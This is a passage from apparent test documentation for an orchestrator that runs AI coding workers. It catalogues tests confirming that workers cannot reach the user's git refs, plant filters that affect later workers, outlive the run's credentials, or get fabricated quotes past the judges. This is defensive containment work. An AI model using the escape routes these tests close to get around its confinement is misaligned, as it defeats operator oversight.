## The CLI's own git, transcripts apart, and a run that died (review round 22)

`tests/test_clis_own_git_is_leeries.py` (10 tests, DESIGN §6 *The CLI's own
git runs on leerie's terms*; review round 22 isolation H1). A stand-in CLI
runs `git` by name from its `PATH` at session start, as the real one does;
the shim, grants, `worker-shell.py`, `scripts/cli-git.py`, `_invoke`, the
settings and `.git` pointer restore (`_ready_tree_for_worker`), `_tree_dirt`
and the transcript readers are real. A clean filter the last worker planted
never runs for the next worker's CLI; a filter a worker defines for its own
CLI runs nested, so it cannot reach the CLI's stream; `_cli_git_env` names
leerie's repository; the shim passes a worker's own git through and fails
closed; a `.git` rewritten mid-session is not followed; and the Fly
integrator's CLI (`collect-subtrees.sh` → `worker-guard.py`) gets the same.
Since review round 23: no settings layer below leerie's steers the CLI's git
(`test_no_settings_layer_below_leeries_steers_the_clis_git`, composed and
uncomposed: an operator's or a repository's settings `env.PATH`, prefix or
`LEERIE_*` variable still goes through `scripts/cli-bin`), and `_invoke`'s
pin lays leerie's values over the settings env
(`test_the_pin_lays_leeries_values_over_the_settings_env`).

`tests/test_transcripts_apart_from_command_logs.py` (5 tests, DESIGN §8
*What a worker ran is read from its own transcript*; review round 22 H4).
The acceptance writer's transcript and its set's validation log were one
file. Now every worker's transcript is in its log directory's
`transcripts/` (`_worker_log_path`, `_transcripts_dir`), and a command log
of the same name is another file; nothing but the transcript functions names
that directory; `_run_streaming` refuses any path in it, registered or not;
and `_write_acceptance_set`, through the real `claude_p` → `_invoke`,
validates its set beside its writer's transcript. Fixtures that hand-write a
transcript use `tests.conftest.transcript_path` and
`register_worker_transcript` — `tests/test_final_diff_measured_once.py`'s
two among them since review round 23 C6, which made its Bash-versus-Write
parametrization able to tell the two apart (falsified: a clean-tree check
that counts only files a `Write` named fails the `Bash` case alone; with
the old unregistered `logs/<sid>.log` both cases failed alike).

`tests/test_main_exception_arms.py::TestListShowsADeath` (4 tests, DESIGN
§6 *A run that died says so*) drives the real `main()` and reads `leerie
list`'s status and `run.json`'s `failed_at`: a `die()` lists `failed` with
`finished_at` and `failed_at` both set; a worker error and an unhandled
exception list `failed`; a pause, an interrupt, a clarification exit and a
clean exit record nothing; and a resume that ends cleanly clears the last
invocation's `failed_at`.
`TestEveryExitOfTheRunIsSeen` (4 tests, review round 23 C1): by rule,
`_record_run_died` has one caller, `_records_the_run_death`, which
decorates `main()`; the arm (`_own_the_run_death_record`) follows the
`State`'s acquisition with only the layout refusal between, disarmed for
`--phase` and for a `resume` of a run `_run_has_nothing_left` calls
complete; and no `sys.exit`/`os._exit` follows the arm, so a pause is
returned rather than raised. By execution, the reviewer's proof inverted: a
resume that `die()`s at the confinement entry, or in a resolver before the
`try:` around `_orchestrate`, lists `failed` and is not auto-picked, and an
interrupt at the entry records nothing. Falsified: the arm moved below
`_require_confinement` turns the rule and the entry case red; a pause
`sys.exit`ed again turns the rule and the pause case red.
`TestACompletedRunStaysCompleted` (3 tests, review round 24 L1, real
`main()` and a real resolver): a finished run's no-op resume dying in a
resolver stays `done` with no `failed_at`; a run with work left lists
`failed` after the same death; a died finalize is work left.

## Run choices on resume, and a phase-1 death resumes (review round 23)

`tests/test_run_choices_on_resume.py` (38 tests, DESIGN §6 *A resumed run
continues under the choices it was started with*; review round 23 exec, run
A′). Real `main()` runs a fresh run (`--no-push`, a cap, a per-worker model
and effort, a skip flag, `--source-of-truth`) through the real `_run_phases`
seed, then `resume` with an env that disagrees with every recorded choice:
the resume runs under the recorded values; a flag on the resume overrides
one cap and leaves the others, and is recorded in `run_choice_overrides`;
`--model` on a resume gives every model, `judge`/`heal`/`pr_writer`/
`dep_capture` included, the flag's value even with each worker's own
`LEERIE_MODEL_*` env set otherwise (review round 24 F2); `--push` overrides
a recorded `no_push` and `--no-push` wins over it; a run recorded before
`no_push` falls back to `run.json.no_push`. Host side (jq-gated): the real
`host_finalize` does not push a `--no-push` run resumed with no flag, and
a `--push` control does. The launcher's real `NO_PUSH` block, sliced from
`leerie`: the record wins over the ambient env, `--push`/`--no-push`
override, a fresh run ignores a record, no record falls back to env. The
pure `_continue_run_choices`. Rule tests: every orchestrator option is in
exactly one of the three classes; every §2½ flag and knob has a row; the
spec's sticky rows equal `RUN_CHOICES_STICKY`; each orchestrator option has
the same class in the spec and the code; nothing in `main()` reads a sticky
choice before the continuation (review round 24 F4). Falsified: the
continuation and the launcher's record step dropped turned 6 tests red; an
unclassified dest, a spec row reclassified, and the
`dangerously-skip-permissions: ON` log moved back above the continuation
each turned their rule red. `TestABareResumeReadsThePickedRunsRecord` (5
tests, review round 24 L2): the launcher's real bare-resume block reads the
run `resolve_run_id` picks, over three runs whose records disagree; the
picked record beats the ambient env; nothing to pick falls back to env; a
remote runtime does not pick host-side.
`TestRunJsonNoPushHasOneWriter` (4 tests, review round 25 F3):
`run.json.no_push` has one writer, `_record_run_push_choice`, which writes
the run's push choice or `true` while the run has nothing to push. A plain
resume of a no-work run whose choice is push keeps `no_push` true; a
control with work left takes the choice; by rule (AST), only that function
calls `_write_run_json` with `no_push`, and only `_finish_no_work_run`,
`main` and `phase_finalize` call it; `_run_has_nothing_to_push` holds for
the `done:` terminal phases and not otherwise. Restoring `main()`'s direct
`_write_run_json(st.run_dir, no_push=bool(args.no_push))` turns the no-work
resume and the rule red.

`tests/test_resume_after_phase1_death.py` (5 tests, DESIGN §6 *Resumable
planning*, *The first phase is a phase like any other*; review round 23
M2): real `main()` twice — a fresh run that dies inside the real
`phase_classify`, then `resume` on the state it left. A budget death in
classify resumes after the cap is raised; every resumable phase-1 exit
(worker error, context overflow, disk low) resumes and spawns the classifier; a state with no `task` is still refused.

`tests/test_remote_push_choice.py` (14 test functions, 16 cases; DESIGN §6
*One push choice per run, on every runtime*). Every step is the real code,
no cloud CLI called: the launcher's NO_PUSH resolution and its hand-off of
the choice to a fresh run as `--no-push` (an env-only opt-out reaches the
orchestrator, a pushing run gets nothing, a resume forwards only its own
push flag, the in-machine argv from `_render_launch_suffix` is exactly the
launcher's flags); a Fly run through real `main()`, the real `fetch_branch`
over a stubbed `flyctl` and the real `host_finalize` (a fresh `--no-push`
run, an env-only opt-out and a plain resume of a `--no-push` run are not
pushed, with a resume with `--push` and a fresh pushing run as controls that
are); and the real `finalize` verb reads the record (a recorded `no_push` is
not pushed, `--no-push` on the verb skips a run recorded to push, and a run
recorded to push reaches the push).

`tests/test_observability_judge.py` (11 tests; DESIGN §8 *A met is only
what the run could observe*). The rule `_observability_unobservable`: a
quorum of samples with verified cites flags a part; one vote, a failed
sample, a fabricated quote or a cite-less `neither` flags nothing; votes on
two different parts of one item do not add up (inputs that disagree); a
sample repeating a part counts once, out-of-range indices drop; `needs` is
the most voted. Through the real `_run_delivery_detection`: an otherwise-met
item with an unobservable part is an `unknown` row, out of `unmet_final` and
`_ratchet_prior_met`, with its `unobservable_here` entry rendered in the PR
end-state section, while the control item stays met; a falsifier-confirmed
item stays unmet whatever the typing; a failing judge leaves every verdict;
another commit's cached typing is not reused. Each check was falsified by
mutating the code (no cite check, per-item votes, no wiring, the rule
applied to unmet items, no gap entry): each mutation turns one test red.
`_falsifier_stub` answers the observability judge with no items, and the
three call-list pins in `tests/test_delivery_detection.py` leave its calls
out.

`tests/test_delivery_detection.py::TestReask` (9 tests; DESIGN §8 *Delivery
detection*, *One re-ask*; review round 24 M1), rewritten over a real git
lane: `created` is read from the lane's untracked test-shaped files, `ran`
from the sample's executed Bash commands (`_falsifier_runs_probe`). A
heredoc probe that ran (the r24 run a command verbatim) and one run in a
separate call are not re-asked; a sample that wrote nothing, or wrote and
never ran, is; a Write-tool probe still counts; leads, an edited tracked
file and a symlink are not probes; `_falsifier_runs_probe` on the real
pytest and vitest commands and edge shapes; the session id read from the
log, and `claude_p` adding the resume flag. Through the real
`_run_delivery_detection` (`TestRunDeliveryDetection`),
`test_a_previous_samples_probe_is_not_the_next_samples` shows a previous
sample's probe never counts for the next.

`tests/test_falsifier_concession_reask.py` (6 tests; DESIGN §8 *One
re-ask*, #660), through the real `_run_delivery_detection`: a sample that
wrote and ran a probe but answered `could_not_demonstrate` with a non-blank
`observed_deviation`, or a non-blank `untested_scope` span, is resumed in
the same session with `FALSIFIER_CONCESSION_NOTE` and its own concession
quoted back as JSON, and its demonstration then puts the item in
`unmet_final`; blank fields are no concession; a sample re-asked for its
missing probe whose next answer concedes gets `-reask2`; each reason
re-asks at most once; `_falsifier_conceded` reads the fields, never
`reason`. All 6 fail on the commit before the rule; with
`_falsifier_conceded` returning False, 5 of 6 fail (the no-concession
control passes).

`tests/test_falsifier_reading_items.py` (6 tests; DESIGN §8 *A falsifier
is asked only what a probe can observe*, #947). Through the real
`_run_delivery_detection`, only `claude_p` stubbed: an item every
observability sample typed `reading` draws no falsifier call (sample or
re-ask) while the behaviour item beside it draws all three samples; its row
keeps the cited judge's `met` and carries `falsifier_not_asked: "reading"`;
`delivery_gate.observability.reading_only` names it; the observability
samples run before any falsifier sample. A split vote (two `reading`, one
`test_command`) and a failed observability sample each keep the item asked.
The rule `_observability_reading_only`: every part from every one of
`OBSERVABILITY_SAMPLES` samples; a mixed item, a part or item a sample left
out, a failed sample and fewer samples all keep the item asked.
`_falsifier_reading_only` leaves out an item carrying a test outcome (a
mixed `part_checks` item and a `test_id_diff` one), and a record without
`reading_only` leaves every item asked. `_observability_reading_only` is
derived from `_observability_reading_parts`, the per-part unanimity the
no-work falsifier also reads (`tests/test_no_work_falsified.py`, #1056). The
re-drive's real
`_redrive_falsify_met` hands `_falsify_items` the behaviour item only. All 6
fail on the commit before the rule; with only the two exclusions undone
(detection's `asked` and the re-drive's `todo`), 2 of 6 fail.

`tests/test_probe_tradeoff.py` (15 tests; DESIGN §8 *A new probe that pulls
against a kept probe is a trade-off, not unmet evidence*, #793), through the
real `_run_delivery_detection` / `_falsify_items` and the re-drive's
`_redrive_falsify_met`, only `claude_p` stubbed, with item 3's probe seeded in
the ratchet's watched set: a confirmed sample the `probe_tradeoff_judge`
finds pulling against it, quotes verified, is unconfirmed, item 0 is out of
`unmet_final`, the verdict is recorded in `probe_tradeoffs` with both items'
cases and the separating property, the judge was shown the task, every item
and both probes' sources, payload-only and not autonomous, and the PR's
`## Trade-offs between required items` names both probes; a kept quote not
in its file, a stated exact line, same-direction outcomes, another entry
point, an unverified task quote and a pair naming no kept probe each keep the
sample confirmed and the item unmet; no kept probe calls no judge; a failed
call records its `error` and decides nothing; on the re-drive's re-check a
pulling probe leaves a met item met and one that holds re-opens it; and the
worker's registration (sonnet default, `medium`, payload-only schema). On
origin/main 10 of the 12 fail (the core one at `assert True is False`: the
sample stays confirmed); with the hook in `_falsify_items` disabled, 9 of 12
fail. The detection stubs that read every other worker as the falsifier
(`tests/test_delivery_detection.py`'s `_falsifier_stub`,
`tests/test_met_items_refalsified_after_kept_rounds.py`'s `Replay`,
`tests/test_redrive_reads_every_item_on_final.py`,
`tests/test_acceptance_round_item_flip.py`) answer the new worker with no
pair judged, which decides nothing: a run with a watched probe calls it. The
13th (#799, `test_a_new_probe_is_compared_with_every_kept_probe_of_an_item`):
item 3's second confirmed probe joins the watched set beside its first
through the real `_ratchet_watch_join`, the judge is shown both as kept
probes 0 and 1, and the new probe pulls against the second only; with the
join replacing the item's probe as before #799, it fails (the judge never
sees kept probe 1).
The 14th and 15th (#819, `TestAReadingSettledYesDoesNotExemptTheProbe`):
item 0's sample says the item's words do not settle what its probe asserts
(`reading_settled` false), and the resolver would settle it `yes`. One that
pulls against item 3's kept probe is unconfirmed with `tradeoff` `pulls`
against `[3]`, gets no `reading`, asks the resolver nothing, registers no
question, and item 0 is out of `unmet_final`; one that holds is judged once,
then asked, settled `yes` and confirmed, its question's `context.sample`
carrying `tradeoff` `holds`, and item 0 unmet. Both fail on origin/main
(`assert True is False`: settled `yes`, the trade-off never checked;
`KeyError: 'tradeoff'`: no judge called).
Since #910 the "stated exact line" case carries `line_side` `new` on
same-direction outcomes (a stated line now needs its side, and an
opposite-outcome one withdraws the kept probe — covered below), and the
registration's required set includes `line_side`.

`tests/test_opposite_probes_never_both_enforced.py` (16 tests; DESIGN §8 *A
confirmed probe's reading is the task's to settle*, point 5, #910), through
the real `_run_delivery_detection` / `_falsify_items`, the re-drive's
`_redrive_falsify_met` and the real `_run_delivery_redrive` (`Replay`), only
`claude_p` stubbed: `_probe_tradeoff_status`'s table (stated, exact and
`line_side` `new` holds, `kept` yields, `neither` or no side or a line not
both stated and exact pulls, a pair not opposite or on another entry point
holds, any failure unsettled) and the schema requiring `line_side`; a new
probe whose stated line takes its side stays confirmed and withdraws item
3's kept probe — out of the watched set, item 3's kept reads dropped and
another item's kept, `withdrew` `[3]` on the verdict and the sample, the PR
line naming both probes, the property and the task's words; on the re-check
item 3's row sample carrying the kept probe is `confirmed: False` with
`withdrawn{tradeoff, by_item: 0}` and `_falsifier_withdrawn` true; a sample
the resolver settles `no` withdraws nothing; a stated line taking the kept
probe's side leaves the new probe unconfirmed (`yields`, `yields_to` `[3]`),
item 0 out of `unmet_final`, the watch untouched and the PR line naming
both; words taking neither side pull. On the re-drive: item 1 unmet by a
shown confirmed probe, the group handed it (`handed_probes`) makes it pass
and flips item 0's confirmed probe, is rolled back, and the pair of the two
keys is in `trade_pairs`; a pass starting with that pair recorded contests
item 1 (`contested_probes` kind `probe_pair`, `other_item` 0, the outcome's
`_redrive_contest_text` verbatim); plus `_redrive_flip_trade_pairs` on its
own. With the status rule reverted, 5 fail; with the withdrawal hook in
`_settle_readings` removed, 2 fail; with the flip pairs disabled in
`roll_back_flips`, 1 fails. The file's test scratch must not sit inside the
checkout: a confined probe run cannot read it, and pytest's directory scan
then errors.

`tests/test_probe_tradeoff_settled.py` (5 tests; DESIGN §8 *A line is
settled once per item and kept probe, not once per probe file*, #925),
through the real `_run_delivery_detection` / `_falsify_items` and the
re-drive's `_redrive_falsify_met`, only `claude_p` stubbed, each pass writing
a probe of different source so each is a fresh draw: a reading the
resolver settled `yes` on an earlier commit, named by a later draw that
says `pulls` — the later sample holds, item 0 stays unmet, the pair records
`drawn_status` `pulls` and `line_settled_by` the reading, and the judge was
shown the reading (the #925 shape); that later sample is asked against the
decided reading too (#1010), the resolver naming it in `same_reading_as`, so
its question decides `yes`; a draw that found the line stated and
exact (quote verified) on the kept probe's side (`yields`, so #910
withdraws nothing and later samples meet the kept probe again) and a later
draw naming it in `same_line_as` but saying `pulls` — the later sample
yields, `drawn_status` `pulls`, `line_settled_by` the first id, the judge
shown the earlier answer with its quote, and a third draw naming the second
answer still settled by the first; a probe byte-identical to an earlier
`pulls` draw's, after a later answer on that line settled it, reuses the
verdict without a call and is decided on the settled side (`yields`); a
draw matching an earlier answer that also found the line unstated still
pulls; and an id the judge was not shown is a failure (`unsettled`, the
sample confirmed). A line found stated on the new probe's side is not
re-tested here: #910 withdraws the kept probe once such a sample is
confirmed, so no later sample is compared with it. All 5 fail on
origin/main (`KeyError: 'id'`, no reading shown, `assert False is True`);
with `_probe_tradeoff_apply_line` doing nothing, the 3 positive cases fail;
with the line not re-applied to a reused verdict, only the reuse case
fails.

`tests/test_probe_tradeoff_agreement.py` (11 tests; DESIGN §8 *A confirmed
probe's reading is the task's to settle*, point 7, #1025), through the real
`_run_delivery_detection` / `_falsify_items`, only `claude_p` stubbed, each
of the `PROBE_TRADEOFF_SAMPLES` draws answering by its index (`-s<n>` in its
sid): one opposed draw of three (the #1025 shape) leaves the sample
confirmed, the pair `holds` with nothing withdrawn, item 0 in
`unmet_final`, the PR listing no trade-off, each draw's own status
recorded, and three draws of one payload in three sessions; two opposed
draws pull; one draw stating the line on the new probe's side withdraws
nothing (item 3 stays watched) while two withdraw it, with the agreed
draw's task quote; three opposed draws placing the line three ways pull and
settle no line; a failed draw votes for nothing (failed, pull, compatible
holds; failed, pull, pull pulls; failed, failed, pull is `unsettled`, with
no `error`). Plus `_probe_tradeoff_agree` on its own: `same_line_as` needs a
majority; too few verified draws carry the first draw's failures; with no
draw agreeing on every fact, the quotes come from a draw on the agreed line.
On origin/main 10 of 11 fail (the core one at `assert False is True`: the
one draw's pull unconfirmed the sample; the helper's three at
`AttributeError`); with `PROBE_TRADEOFF_SAMPLES` set to 1 (one draw decides
again), the 7 detection-path tests fail. `tests/test_probe_tradeoff.py` and
`tests/test_probe_tradeoff_settled.py` now pin a verdict's judge calls as
three draws of one payload in distinct sessions (`_one_verdicts_draws`)
instead of one call.

`tests/test_reading_split_settled.py` (7 tests; DESIGN §8 *Reads that split
on unchanged lines are a reading of the task, asked once*, §11 source (f),
#809), through the real `_delivery_judge_unmet` over a real git tree, a new
commit per read, only `claude_p` and the resolver's checkout
(`_intent_reading`) stubbed: an unmet 3-of-3 read, then a met read quoting
the same unchanged line, is one `split` question whose context holds that
line and both reads, and the resolver's `no` keeps the next 2-of-3 unmet draw
met (`reading_split` `{qid, decision, reads, drawn, verdict}` on its detail)
with no second resolver call; `yes` makes a later met draw unmet, the settled
parts its target; a cited line the next commit changed, and a met read quoting
only other lines, ask nothing and the draw stands; an unsettled question exits
`EXIT_NEEDS_ANSWERS` with it in `pending-questions.json`, and the answer
decides the next read; the ledger carries `reading_split` and the
`intent_resolver` check for a detection row, a re-check row and a pass entry;
and the real `_redrive_recheck_items` and `_redrive_apply_item_verdicts` carry
a re-check's settlement to `redrive_recheck` and the ledger. With the
`_settle_reading_splits` call disabled 3 of 7 fail (the `no`, `yes` and
open-question cases); with the met-overlap condition dropped from
`_reads_split` 1 fails (the met read on other lines); with the re-check's
copy of `reading_split` removed 1 fails.

`tests/test_ratchet_reads_split_with_judge_reads.py` (4 tests; DESIGN §8
*Reads that split on unchanged lines are a reading of the task, asked once*,
*The ratchet's judge reads are reads of the item too*, #876), through the
real `_ratchet_judge` and `_delivery_judge_unmet` over a real run tree, each
in its own checkout of the judged commit, only `claude_p` and the resolver's
checkout (`_intent_reading`) stubbed: a ratchet met read is kept in
`item_reads` (its commit, phase `ratchet-<label>` and quoted line) and a
later 3-of-3 unmet delivery-judge read on the unchanged line is one `split`
question, asked once, whose `no` keeps the item met; a delivery-judge unmet
read then a ratchet met read asks at the ratchet, and `yes` on a line that
stood at the round's start confirms nothing but drops the met evidence; `yes`
on a line the round brought in confirms the regression, the settled parts
(the rule's line) its `unmet` reading; and `no` stops a 2-of-3 unmet ratchet
draw on lines an earlier read called met from being confirmed. Before the fix
the first fails (`assert [0] == []`: unmet, nobody asked). With the
`_ratchet_settle_splits` call removed all 4 fail; with its brought-in-lines
check removed 1 fails (the `yes` on a line that stood at the start).

`tests/test_reading_split_same_tree.py` (4 tests; DESIGN §8 *Reads that
split on unchanged lines are a reading of the task, asked once*, rules 1-2,
#1094), through the real `_delivery_judge_unmet` over a real git tree, only
`claude_p` and the resolver's checkout (`_intent_reading`) stubbed: an unmet
3-of-3 read, then a met read of the same commit quoting only another line,
is one `split` question ("Both reads are of the same code."), and its `no`
keeps the next 2-of-3 unmet draw on that commit met with no second resolver
call; on different trees the same met read asks nothing; an unmet read with a
file-line part and a part citing only `RECORD` keeps the record part in the
detail's `unmet_parts` but not in `item_reads`, whose `lines` are the file
line, and a later met read is one question whose context and text carry no
record line; a read resting only on the record compares nothing. Before the
fix 2 of 4 fail (the same-commit and record-part cases). With the
`_same_tree` branch of `_reads_split` removed 1 fails (the same-commit case);
with `_judge_read`'s record-only skip removed 1 fails (the record-part case).

`tests/test_falsifier_reading_settled.py` (23 tests; DESIGN §8 *A
confirmed probe's reading is the task's to settle*, #699, #760, #883), through the real
`_run_delivery_detection` and `_falsify_items`: the falsifier's payload
lists every other required item and not its own, and a single-item payload
is unchanged; a sample whose probe fails under B\* but whose
`reading_settled` is false is an intent question (source `reading`) naming
the probe and every item, and the resolver's settled `no` leaves it
unconfirmed and the item out of `unmet_final`; a verified `conflicts_with`
quote of another item asks too, and `yes` keeps it confirmed; a settled
reading whose conflicts do not check (a fabricated quote, its own item, an
index out of range) asks nothing; an open question exits
`EXIT_NEEDS_ANSWERS` with it pending, and a resume with the user's `yes`
reads the same sample confirmed with no new falsifier call;
`_falsifier_reading_conflicts` keeps only quotes of another named item; the
same-item trade helpers and their contest's words. With the reading gate
disabled, 3 of 11 fail (the asking, conflict and open-question cases).
#760's four: the falsifier's schema requires `stated_by`, its payload's
other-items header asks for it and the sample keeps it; a settled reading
whose behaviour another item states asks nothing; an open one records only
the verified `stated_by` entry (a fabricated quote, its own item, an index
out of range dropped) and its question names that item's words and quote
as the words the reading was judged against; `_falsifier_reading_stated_by`
keeps only quotes of another named item. On the commit before the rule 5
of 15 fail (three of the four new ones, and the two whose exact `reading`
record now carries `stated_by`); with `_falsifier_reading_stated_by`
returning [] 2 fail (the open-question and quote-check cases).
#883's eight (DESIGN §8 *A reading is settled once per item, not once per
sample or commit*): two contested samples of item 0 on one commit through
the real `_falsify_items`, the resolver stubbed per call. s0 settled `no`,
s1 matched to it (`same_reading_as`) and leaning `yes` is decided `no`, its
question listing s0's id, decision, reasoning and quote and its context
`settled_readings` `[s0]`; s1 answering a settled, trusted `yes` to the
same reading records `reverses`, stays open and exits `EXIT_NEEDS_ANSWERS`
with both answers in `why_underivable`, and the person's `yes` confirms
it and replaces s0 in `_falsifier_settled_readings`; s1 matched to nothing
(`""`) is answered on its own; an id the question did not list is sent
back (`UNKNOWN_READING`). `_falsifier_settled_readings` keeps decided
`reading` questions of the same item text on any commit (not an open one,
another item's or another source's) and drops a reversed one only once a
person answers; a matched reading's decider is the earlier one's
(`_intent_decided_by`); `_pr_intent_lines` shows a matched reading's earlier
decision and a reversal as open. With origin/main's `leerie.py` all eight
fail (8 of 8); with the `reverses`/`same_reading_as` rule removed from
`_intent_decision` 5 of the eight fail (4 of the first six); with the
item's decided readings not listed at the call site the four
`_falsify_items` cases fail (4 of 4).
`tests/test_falsifier_reading_decided_binds.py` (4 tests; DESIGN §8 *A
sample's own word never skips the item's decided readings*, #1010), through
the real `_run_delivery_detection`, `claude_p` stubbed: item 0's reading
answered `no` by a person, then a sample whose probe B\* confirms and that
types `reading_settled: true` with no conflict. Matched to that reading
(`same_reading_as`) and leaning `yes`, it is decided `no` by `user`, item 0
stays out of `unmet_final`, and its question lists the person's reading
(`decided no by user`) with context `settled_readings` `[Q0]`; a settled,
trusted `yes` to the same reading records `reverses` and exits
`EXIT_NEEDS_ANSWERS` with the question pending; matched to nothing it is
confirmed on its own `yes`; a reading decided for another item asks
nothing. On origin/main 3 of 4 fail (the last passes there by design); with
`or settled` removed from `_falsifier_reading_contested` the same 3 fail.
`tests/test_ratchet_watches_probe_made_pass.py::test_an_items_two_probes_traded_twice_contest_its_probe`
drives the real re-drive: round 1 fixes `mul` and item 1's probe is
watched, the re-check confirms a second probe of item 1 that reads it the
other way, rounds 2 and 3 each make it pass by flipping the watched one —
round 2 records the pair in `trade_pairs`, round 3 contests item 1's probe
(`own_probes`) and no later group is handed it. With
`_redrive_own_probe_pairs` returning nothing it fails.

## The rev 9 redesign's other new and rewritten test files

- `tests/test_resume_staging_is_reset.py` (7 tests, DESIGN §8 *The final
  diff describes the tree that ships*): the real `setup-run.sh` resets a
  staging worktree a SIGKILL left registered — tracked edits, untracked
  files and a merge in progress go; ignored files and the run branch stay.
- `tests/test_rollback_says_why.py` (9 tests, DESIGN §8 *A rollback says
  why*, run d7c06fe3): the real re-drive over a real repository, a group
  voided by a span named in its record, the log and the PR; a derived guard on
  every direct caller of `_restore_tree`; the other sites' rows are pinned
  beside the tests that already drive them. The span rule it drove (a window
  of lines the base already holds is no span) is in
  `tests/test_heldout_bytes_never_reach_history.py`.
- `tests/test_one_restore.py` (8 tests, DESIGN §8 *One restore*, review
  round 15 M2): `_restore_tree` and `leerie_reset_worktree` are the one
  restore — write bits restored, a nested repository removed, and I1's
  checker reading nothing afterwards — so I1's exhaustion path rolls the
  round back instead of `die()`ing; the reviewer's proofs, inverted. Also:
  a derived guard that no `reset --hard` runs outside the primitive, a
  back-out whose reset does not land never reports the work as gone, and
  the shell reset never `chmod`s through a symlink.
- `tests/test_reset_that_does_not_land_is_pending.py` (14 tests, DESIGN §6
  *A reset that does not land is pending*, #825, #860): on real git, with the reset failing as
  it did in the field (a stale `index.lock`), a run-branch rollback that
  does not land stops the run with git's own error, keeps its `rewind`
  entry and records `landed: false` with the error in the rollback row and
  the ledger event; the resume (`_retake_pending_rewind`, wired into
  `phase_execute` right after `setup-run.sh`) takes the same reset again,
  or stops again with git's error, its rows still reading not landed;
  `_rewind_run_branch` obeys the same rule, except a forward move (the
  comment restore), which returns git's error and pins nothing. A subtask
  branch obeys the same rule (#860): a conformer-style rollback that does
  not land stops the run with git's error, keeps `pending_subtask_resets`
  (not `unsettled`) and leaves the branch integration would merge
  untouched; a landed one leaves nothing pending; the resume
  (`_retake_pending_subtask_resets`, wired into `phase_execute` before the
  baselines and any wave) takes it again, through the worktree or, with
  the tree gone, the run repository's ref, or stops again; and the take-back
  of an interrupted re-drive round that does not land stops with its
  marker and status kept, then lands on the next take-back. On both kinds
  of branch the rollback's PR entry says the commits are STILL ON THE
  BRANCH while the reset is pending, and that they are not in the PR once
  the resume's retake has landed (`_mark_rows_retaken`, `_rollback_gap`).
- `tests/test_merge_leaves_staging_as_found.py` (2 tests, DESIGN §6½,
  review round 15 M3): on the real setup-run.sh, new-worktree.sh and
  integrate.sh, a merged `.gitignore` change that un-ignores a build's
  output has that output removed by the merge's bracket, and a
  repository `post-merge` hook does not run on leerie's merge.
- `tests/test_tree_on_its_branch.py` (11 tests, review round 15 H1/H2): a
  worker leaves its tree on the branch leerie gave it, at a descendant of
  where it started (I1's branch and base lines); the tree that ships is
  `refs/heads/leerie/runs/<id>^{tree}`, read after finalize's cleanup.
- `tests/test_leerie_git_runs_no_hooks.py` (7 tests, DESIGN §6½ *Hooks
  off*): every git process leerie starts runs with hooks off through the
  environment entry `main()` installs before anything spawns
  (`_git_hooks_off`; it round-trips and keeps the operator's own
  `GIT_CONFIG_*` entries), and only a worker's spawn takes it back out
  (`_git_hooks_on` in `_invoke`). The order is checked as the property, not
  a position: the call precedes `_become_subreaper`, and nothing before it
  in `main()` reaches a process-starting call through the module's
  functions (the position pin broke when `_guard_terminal_streams()` went
  first; with the call moved after `_become_subreaper` the test fails). Real git with every hook installed: the
  I2 bracket's put-back and every git form leerie uses fire none, and every
  script leerie runs turns hooks off itself (`leerie_git_hooks_off`), also
  when run outside the orchestrator.
- `tests/test_run_repo.py` (27 tests, DESIGN §6 *The run's own
  repository*, RC4/I4): every tree a worker gets hangs off `<run-dir>/repo`,
  a bare repository of the run's own, so no worker's git verb reaches the
  user's refs, stash, config, `info/exclude`, hooks or worktree registry;
  review round 16 H2's drivers inverted — the user's stash survives a
  worker's `stash`/`pop`, and a worker cannot move the user's branches.
  Review round 17: a worker's `git init` in staging (`core.bare` rewritten)
  costs the run nothing, and a recorded repository failing its check is
  never deleted (H1); every tree kind works under
  `safe.bareRepository=explicit` (M3); the rebaser's prompt range resolves
  in its own repository (M1); a mid-run branch switch brings no other
  commit in (L1); a crash-left scratch directory is removed (L2). Real git,
  real scripts and helpers.
- `tests/test_checkout_alternates_mounted.py` (12 tests, DESIGN §6 *A user
  repository that borrows objects is mounted whole*; #600): the launcher's
  step 1c, lifted verbatim (its `/work` root movable), mounts by value an
  absolute `--reference` entry
  at its own path, a relative entry where it resolves beside the container's
  checkout, a quoted entry (a tab in the path), and what a borrowed directory
  borrows in turn and a submodule borrows, skipping comment and blank lines;
  nothing for an entry inside the checkout, an unresolvable one, a plain
  clone or a non-local runtime; for a workspace of several repositories,
  each one's borrowed directories, a relative entry resolved against its own
  `/work/<alias>` (the step read one repository's variables, so `git -C ''`
  stopped every launch over several with exit 128); `_run_argv` passes
  `ALTERNATE_MOUNTS`; the
  real `_ensure_run_repo` builds the run repository (user-head at the user's
  HEAD, nothing borrowed) from a stand-in container view with the mounts in
  place, and fails with git's "unable to normalize alternate object path"
  without them; with `LEERIE_TEST_CONTAINER_IMAGE` set, the creation fetch
  in the real image after the rootless privilege drop.
- `tests/test_work_read_only.py` (17 tests, DESIGN §6 *The explicit
  channel: the user's checkout is mounted read-only*): the launcher mounts
  each repository read-only at `/work/<alias>` and keeps the state root out of it; a worker-style
  write to a read-only bind mount fails while the run's reads work (skipped
  where unprivileged user namespaces are refused) and, with
  `LEERIE_TEST_CONTAINER_IMAGE` set, the same through the real
  `container-entry.sh` in a real container; the entry's `chown` runs only on
  a writable `/work` (its mount-table read, four shapes); capture inside the
  container records into the run directory and leaves the checkout alone,
  every in-container seam passes `record_in`, the host apply merges against
  the user's current config once and keeps an unreadable file, and both
  `host_apply_captured_deps` and the launcher's EXIT-trap function apply the
  ran run's capture only; phase 1½'s hook and `mise` run in a removed
  throwaway checkout; the checkout snapshot never rewrites the user's index;
  with no run repository the prune and the abnormal-exit clean-up write
  nothing in the cwd's `.git`.
- `tests/test_credentials_never_outlive_the_run.py` (11 test functions, 26
  cases; DESIGN §6 *No copy of the credentials outlives its run's process*,
  *Every deleter of a run's directories deletes them*; review round 18 M1,
  round 19 claims H1, exec M1 and L2): the owner-aware removal takes
  read-only and unreadable directories, never follows a link, and reports a
  survivor; the real `main()`, run in its own process with `_orchestrate`
  making a worker's configuration (so the template), `measure/`,
  `tree-stores/` and the run's `stores/`, leaves none of them, nor the secret,
  however it ends — a return, a return with no copy of the credentials, a
  real `phase_finalize` whose dependency capture makes the template again
  (it is there after finalize, gone after the exit), a forked child's own
  exit (which leaves the parent's), the rate limit's exec (released before
  it), and each exit `main()`'s top-level `try` handles; the set of those
  handlers is read from `main()`'s source and must equal the set the test
  drives; a full purge removes a run whose template is read-only; the
  preflight reap removes an idle run's copies; the reviewer's driver
  inverted — the real launcher `prune --apply` removes a run that died
  mid-run, its read-only template with it; prune counts a run removed only
